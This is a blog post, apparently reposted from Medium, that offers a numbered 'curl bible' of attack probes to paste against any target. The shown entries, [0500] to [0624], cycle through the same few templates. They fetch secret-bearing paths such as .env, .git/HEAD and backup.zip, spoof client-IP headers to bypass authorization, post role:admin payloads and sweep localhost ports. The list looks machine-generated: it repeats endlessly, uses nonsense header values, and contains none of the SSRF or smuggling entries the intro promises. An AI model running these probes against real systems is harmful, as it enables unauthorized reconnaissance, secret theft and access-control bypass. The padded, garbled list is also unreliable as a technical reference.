# The 4-Letter Command Quietly Running the Entire Internet — Here’s the Keys

- **Source URL:** https://medium.com/@dntaskmehow/the-4-letter-command-quietly-running-the-entire-internet-heres-the-keys-b459b5c71dc3
- **Fetched from:** https://medium.com/feed/@dntaskmehow
- **Fetched:** 2026-12-20
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15054 (id 15054)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
By: dontaskmehow

Every pipeline you depend on speaks it.

Every API gateway obeys it.

Every breach headline you scroll past probably started with someone typing four letters and meaning business.

*curl.*

Not a framework. Not a brand. Not a startup pitch. A blade so old it became invisible — while the internet built skyscrapers on top of it. DevOps ships with it. Scrapers breathe it. Load balancers pretend they do not see it. Bug hunters weaponize it because HTTP was never designed to be polite forever — it was designed to move.

This piece is not a tutorial for tourists.

***Below*** is a massive curl arsenal I’ve put together for you: one thousand separated strikes —

- transport torture
- host routing games
- SSRF matrices
- smuggling probes
- GraphQL pries
- OAuth logic fractures
- ***full curl*** → grep → echo chains that turn a single response into a map. Copy one line. Paste into terminal. Read what comes back. The machine tells the truth if you ask the right way.

Before you scroll: replace ***{TARGET}, {HOST}, {IP}, {PROXY}, {CALLBACK}*** on every line that needs them. Export once. Fire with intent. Index by bracket number ***\[0001\]–\[1000\]*** when you want surgical shots instead of spray.

*The internet runs on curl. Most people use ten flags. You are about to meet the other nine hundred and ninety nine.*

ᡕᠵデ气亠 💥— dntaskmehow — CURL BIBLE

As much of I can put here

Rest is on My Github 👇

[https://github.com/dntaskmehow/BountyTools/blob/main/Curl-Bible.txt](https://github.com/dntaskmehow/BountyTools/blob/main/Curl-Bible.txt)

\[0500\]

curl -vk "{TARGET}" -H "Range: bytes=0-153" -w "range:%{http\_code}\n" -o /tmp/r153.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0501\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe154" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0502\]

curl -vk -G "{TARGET}" --data-urlencode "q=test155" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0503\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 156" -H "Content-Type: application/json" -d '{"id":156,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0504\]

echo "probe 157"; curl -sk "http://127.0.0.1:1181/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0505\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe158" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0506\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/159" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0507\]

curl -vk "{TARGET}" -H "Range: bytes=0-160" -w "range:%{http\_code}\n" -o /tmp/r160.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0508\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe161" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0509\]

curl -vk -G "{TARGET}" --data-urlencode "q=test162" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0510\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 163" -H "Content-Type: application/json" -d '{"id":163,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0511\]

echo "probe 164"; curl -sk "http://127.0.0.1:1188/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0512\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe165" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0513\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/166" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0514\]

curl -vk "{TARGET}" -H "Range: bytes=0-167" -w "range:%{http\_code}\n" -o /tmp/r167.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0515\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe168" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0516\]

curl -vk -G "{TARGET}" --data-urlencode "q=test169" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0517\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 170" -H "Content-Type: application/json" -d '{"id":170,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0518\]

echo "probe 171"; curl -sk "http://127.0.0.1:1195/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0519\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe172" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0520\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/173" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0521\]

curl -vk "{TARGET}" -H "Range: bytes=0-174" -w "range:%{http\_code}\n" -o /tmp/r174.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0522\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe175" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0523\]

curl -vk -G "{TARGET}" --data-urlencode "q=test176" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0524\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 177" -H "Content-Type: application/json" -d '{"id":177,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0525\]

echo "probe 178"; curl -sk "http://127.0.0.1:1202/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0526\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe179" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0527\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/180" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0528\]

curl -vk "{TARGET}" -H "Range: bytes=0-181" -w "range:%{http\_code}\n" -o /tmp/r181.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0529\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe182" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0530\]

curl -vk -G "{TARGET}" --data-urlencode "q=test183" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0531\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 184" -H "Content-Type: application/json" -d '{"id":184,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0532\]

echo "probe 185"; curl -sk "http://127.0.0.1:1209/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0533\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe186" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0534\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/187" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0535\]

curl -vk "{TARGET}" -H "Range: bytes=0-188" -w "range:%{http\_code}\n" -o /tmp/r188.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0536\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe189" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0537\]

curl -vk -G "{TARGET}" --data-urlencode "q=test190" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0538\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 191" -H "Content-Type: application/json" -d '{"id":191,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0539\]

echo "probe 192"; curl -sk "http://127.0.0.1:1216/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0540\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe193" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0541\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/194" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0542\]

curl -vk "{TARGET}" -H "Range: bytes=0-195" -w "range:%{http\_code}\n" -o /tmp/r195.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0543\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe196" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0544\]

curl -vk -G "{TARGET}" --data-urlencode "q=test197" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0545\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 198" -H "Content-Type: application/json" -d '{"id":198,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0546\]

echo "probe 199"; curl -sk "http://127.0.0.1:1223/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0547\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe200" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0548\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/201" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0549\]

curl -vk "{TARGET}" -H "Range: bytes=0-202" -w "range:%{http\_code}\n" -o /tmp/r202.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0550\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe203" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0551\]

curl -vk -G "{TARGET}" --data-urlencode "q=test204" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0552\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 205" -H "Content-Type: application/json" -d '{"id":205,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0553\]

echo "probe 206"; curl -sk "http://127.0.0.1:1230/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0554\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe207" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0555\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/208" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0556\]

curl -vk "{TARGET}" -H "Range: bytes=0-209" -w "range:%{http\_code}\n" -o /tmp/r209.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0557\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe210" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0558\]

curl -vk -G "{TARGET}" --data-urlencode "q=test211" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0559\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 212" -H "Content-Type: application/json" -d '{"id":212,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0560\]

echo "probe 213"; curl -sk "http://127.0.0.1:1237/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0561\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe214" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0562\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/215" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0563\]

curl -vk "{TARGET}" -H "Range: bytes=0-216" -w "range:%{http\_code}\n" -o /tmp/r216.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0564\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe217" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0565\]

curl -vk -G "{TARGET}" --data-urlencode "q=test218" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0566\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 219" -H "Content-Type: application/json" -d '{"id":219,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0567\]

echo "probe 220"; curl -sk "http://127.0.0.1:1244/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0568\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe221" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0569\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/222" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0570\]

curl -vk "{TARGET}" -H "Range: bytes=0-223" -w "range:%{http\_code}\n" -o /tmp/r223.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0571\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe224" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0572\]

curl -vk -G "{TARGET}" --data-urlencode "q=test225" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0573\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 226" -H "Content-Type: application/json" -d '{"id":226,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0574\]

echo "probe 227"; curl -sk "http://127.0.0.1:1251/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0575\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe228" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0576\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/229" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0577\]

curl -vk "{TARGET}" -H "Range: bytes=0-230" -w "range:%{http\_code}\n" -o /tmp/r230.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0578\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe231" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0579\]

curl -vk -G "{TARGET}" --data-urlencode "q=test232" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0580\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 233" -H "Content-Type: application/json" -d '{"id":233,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0581\]

echo "probe 234"; curl -sk "http://127.0.0.1:1258/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0582\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe235" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0583\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/236" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0584\]

curl -vk "{TARGET}" -H "Range: bytes=0-237" -w "range:%{http\_code}\n" -o /tmp/r237.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0585\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe238" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0586\]

curl -vk -G "{TARGET}" --data-urlencode "q=test239" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0587\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 240" -H "Content-Type: application/json" -d '{"id":240,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0588\]

echo "probe 241"; curl -sk "http://127.0.0.1:1265/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0589\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe242" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0590\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/243" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0591\]

curl -vk "{TARGET}" -H "Range: bytes=0-244" -w "range:%{http\_code}\n" -o /tmp/r244.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0592\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe245" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0593\]

curl -vk -G "{TARGET}" --data-urlencode "q=test246" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0594\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 247" -H "Content-Type: application/json" -d '{"id":247,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0595\]

echo "probe 248"; curl -sk "http://127.0.0.1:1272/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0596\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe249" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0597\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/250" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0598\]

curl -vk "{TARGET}" -H "Range: bytes=0-251" -w "range:%{http\_code}\n" -o /tmp/r251.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0599\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe252" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0600\]

curl -vk -G "{TARGET}" --data-urlencode "q=test253" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0601\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 254" -H "Content-Type: application/json" -d '{"id":254,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0602\]

echo "probe 255"; curl -sk "http://127.0.0.1:1279/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0603\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe256" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0604\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/257" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0605\]

curl -vk "{TARGET}" -H "Range: bytes=0-258" -w "range:%{http\_code}\n" -o /tmp/r258.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0606\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe259" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0607\]

curl -vk -G "{TARGET}" --data-urlencode "q=test260" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0608\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 261" -H "Content-Type: application/json" -d '{"id":261,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0609\]

echo "probe 262"; curl -sk "http://127.0.0.1:1286/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0610\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe263" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0611\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/264" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0612\]

curl -vk "{TARGET}" -H "Range: bytes=0-265" -w "range:%{http\_code}\n" -o /tmp/r265.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0613\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe266" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0614\]

curl -vk -G "{TARGET}" --data-urlencode "q=test267" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0615\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 268" -H "Content-Type: application/json" -d '{"id":268,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0616\]

echo "probe 269"; curl -sk "http://127.0.0.1:1293/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0617\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe270" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0618\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/271" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0619\]

curl -vk "{TARGET}" -H "Range: bytes=0-272" -w "range:%{http\_code}\n" -o /tmp/r272.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0620\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe273" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0621\]

curl -vk -G "{TARGET}" --data-urlencode "q=test274" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0622\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 275" -H "Content-Type: application/json" -d '{"id":275,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0623\]

echo "probe 276"; curl -sk "http://127.0.0.1:1300/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0624\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe277" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0625\]

